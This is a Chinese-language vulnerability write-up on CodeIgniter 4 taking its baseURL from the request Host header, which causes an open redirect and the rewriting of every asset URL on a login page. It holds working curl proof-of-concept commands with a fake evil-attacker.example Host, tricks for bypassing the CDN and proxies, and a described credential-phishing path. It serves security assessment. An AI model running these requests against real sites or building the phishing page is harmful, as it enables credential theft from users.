# CodeIgniter 4 baseURL 由请求 Host 逐字派生 → 302 开放重定向 + 整页资源域劫持

## 1. 根因与适用面
- CI4 的 `Config\App::$baseURL` 留空（或依赖自动探测）时，框架把 `$_SERVER['HTTP_HOST']` 当作 baseURL。
- 同一份 baseURL 同时被用于：`redirect()->to()`/`site_url()` 生成的 **302 Location**，以及视图里 `base_url('assets/...')` 生成的**全部绝对 URL**。
- 结果：任何一个 `Host:` 头都能同时控制「跳去哪里」和「页面从哪个域加载 JS/CSS/图标/调试器脚本」。
- 前提：① 目标为 CI4 应用且 baseURL 未写死；② 框架/反代未做 Host 白名单；③ 能直连源站（CDN 前置时需 `--resolve`）。
- 零账号、零 Cookie、无需任何写操作。

## 2. 复现（实测口径）
```bash
H='<admin-host>'; IP='<origin-ip>'; EVIL='evil-attacker.example'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
C="curl -sk --noproxy '*' -A $UA --resolve $H:443:$IP"

# ① 基线：真实 Host
$C -D - -o /dev/null "https://$H/"

# ② 开放重定向（决定性证据 1）
$C -H "Host: $EVIL" -D - -o /dev/null "https://$H/"
# HTTP/1.1 302 Found
# Server: nginx/1.22.1
# Set-Cookie: ci_session=<REDACTED>; Max-Age=7200; path=/; HttpOnly; SameSite=Lax
# Location: https://evil-attacker.example/auth/login        ← 完全由请求 Host 决定，无白名单

# ③ 整页资源劫持（决定性证据 2）
$C -H "Host: $EVIL" "https://$H/auth/login" -o ev_page.html
grep -o "https://$EVIL/[^\"]*" ev_page.html | sed "s|https://$EVIL/||" | cut -d/ -f1-2 | sort | uniq -c | sort -rn
grep -o "https://$EVIL/" ev_page.html | wc -l
```
实测分布（登录页 200 / 27826B，25 处绝对 URL 全部改写为 EVIL 域）：
```
     10 assets/plugins      ← jquery / bootstrap / web-fonts / font-awesome
      8 assets/css          ← style / skins / dark-style / colors / funnel
      5 assets/img          ← brand / favicon 等
      1 assets/js
      1 ?debugbar           ← <script id="debugbar_loader" src="https://<EVIL>/?debugbar">
```
页内表单仍是 `<form method="POST" action="/auth/login">`（相对路径），**口令提交目标不变**，但页面外观、JS、favicon 全部由验证者域提供 ⇒ 可投放与官方几乎一致的登录页 + 任意采集/改写 JS，实现高可信度口令钓鱼。

## 3. 根因坐实（CI4 config 面板）
```bash
DT=$(grep -o 'data-time="[0-9.]*"' ev_page.html | head -1 | grep -o '[0-9.]*')
$C "https://$H/?debugbar_time=$DT" -o prof.html
grep -o 'Base URL: [^<]*' prof.html
# Base URL: https://evil-attacker.example/
```
对照：`Host: <真实域>` → `Base URL: https://<真实域>/`；`Host: 83.141.71.57.nip.io` → `https://83.141.71.57.nip.io/`；带端口 `:18080` 被丢弃，`X-Forwarded-Proto` 无效。

## 4. 阴性对照（区分真伪）
```bash
$C -H "Host: evil-xfh.example" -H "X-Forwarded-Host: evil-xfh.example" "https://$H/auth/login" -o cf.html
grep -c 'evil-xfh.example' cf.html     # 0 ⇒ 只有 Host 头参与派生，排除代理头误报
```
- 经 Cloudflare 边缘（`--resolve ...:443:104.26.9.15`）同请求 → HTTP/2 **403**（cf-ray），说明该面只在**源站直连**信道成立。
- 源站为 nginx `default_server` catch-all（多 IP 同行为），故 `http(s)://<源站IP>/` + 任意 Host 亦可触发。

## 5. 失败时的常见原因
1. 经 CDN/WAF 访问：SNI 与 Host 不一致被边缘拒绝或 Location 被改写 → 必须 `--resolve <host>:443:<origin_ip>`。
2. 走平台 mitm/记录代理：响应被改写或 TLS EOF → 一律 `--noproxy '*'`（或 requests `trust_env=False`）。
3. 站点把 `Config\App::$baseURL` 写死成固定域 → Location 不随 Host 变，本面不成立（这就是本条的唯一证伪条件）。
4. 反代只认 `X-Forwarded-Host`（CI4 `proxyIPs` 未配）→ 先做第 4 节单变量对照，再决定是否改试 XFH / `Forwarded`。

## 6. 边界（不要过度主张）
- 响应头为 `cache-control: no-store, no-cache, must-revalidate` / `cf-cache-status: DYNAMIC`，**无缓存投毒面**。
- `ci_session` Cookie 无 `Domain` 属性，作用域仍是目标域，**不构成会话窃取**。
- 危害落在用户侧信任：开放重定向 + 前端资产域劫持（钓鱼/JS 注入/外观篡改），服务端数据面不受影响。

## 7. 与同主机其它条目的关系
本条与 DebugBar profile 匿名读取（`codeigniter4-debugbar-profile-unauth-cookie-collect`）根因相近（都源于生产环境 `Environment=development` 与 baseURL 自动探测），但危害路径不同：那条是**服务端信息泄露**，本条是**用户侧重定向/资源域信任**，不重复。